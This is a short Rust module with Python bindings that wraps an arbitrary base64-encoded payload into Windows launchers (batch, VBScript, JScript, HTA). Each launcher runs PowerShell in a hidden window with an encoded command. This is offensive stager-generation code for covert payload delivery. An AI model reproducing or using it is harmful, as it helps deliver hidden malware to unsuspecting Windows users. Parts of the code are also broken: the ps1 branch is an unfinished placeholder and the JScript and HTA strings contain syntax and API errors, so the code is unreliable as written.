use pyo3::prelude::*;
use base64::{Engine as _, engine::general_purpose};

pub fn wrap(data: Vec<u8>, format: &str) -> PyResult<String> {
    let base64 = general_purpose::STANDARD.encode(&data);
    
    match format {
        "bat" => Ok(format!("powershell -nop -w hidden -enc {}", base64)),
        "vbs" => Ok(format!("Dim x:x=WScript.CreateObject(\"WScript.Shell\"):x.run \"powershell -nop -w hidden -enc {}\"", base64)),
        "ps1" => Ok(format!("[byte[]]$p=0x{};...", base64)), // Simplified
        "js" => Ok(format!("var a=new ActiveXObject(\"WScript.Shell\"):a.Run(\"powershell -nop -w hidden -enc {}\",0,true)", base64)),
        "hta" => Ok(format!("<html><script>var p=new ActiveXObject(\"WScript.Shell\");p.Run(\"powershell -nop -w hidden -enc {}\");WScript.Quit();</script></html>", base64)),
        _ => Ok("Unknown".to_string())
    }
}
